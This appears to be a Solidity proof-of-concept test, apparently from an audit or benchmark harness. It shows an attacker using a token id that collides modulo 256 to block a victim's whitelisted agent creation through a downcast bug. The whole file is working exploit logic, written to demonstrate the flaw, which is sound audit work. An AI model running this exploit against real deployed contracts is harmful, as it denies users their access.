// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9105_L01_r3 is ExhibitHarness {
    MockERC721 nft;

    function _tryWhitelistCreate(address user, bytes32 pid, uint256 tokenId) internal returns (bool ok) {
        vm.prank(user);
        try blueprint.createAgentWithWhitelistUsers(pid, "proposal", address(0), "url", tokenId) {
            ok = true;
        } catch {
            ok = false;
        }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);

        uint256 lowId = 5;
        uint256 highId = lowId + 256;

        nft.mint(attacker, lowId);
        nft.mint(victim, highId);

        address[] memory wl = new address[](2);
        wl[0] = attacker;
        wl[1] = victim;
        blueprint.setWhitelistAddresses(wl);

        // Attacker poisons the colliding slot via whitelist path
        bool okAttacker = _tryWhitelistCreate(attacker, bytes32(uint256(1)), lowId);
        assertTrue(okAttacker, "attacker whitelist create failed");

        // Victim attempts whitelisted creation with high token id (collides mod 256)
        bool okVictim = _tryWhitelistCreate(victim, bytes32(uint256(2)), highId);

        // Harmful outcome: victim blocked. Fails if no downcast bug exists.
        assertFalse(okVictim, "victim was blocked (vulnerability exists)");
    }
}
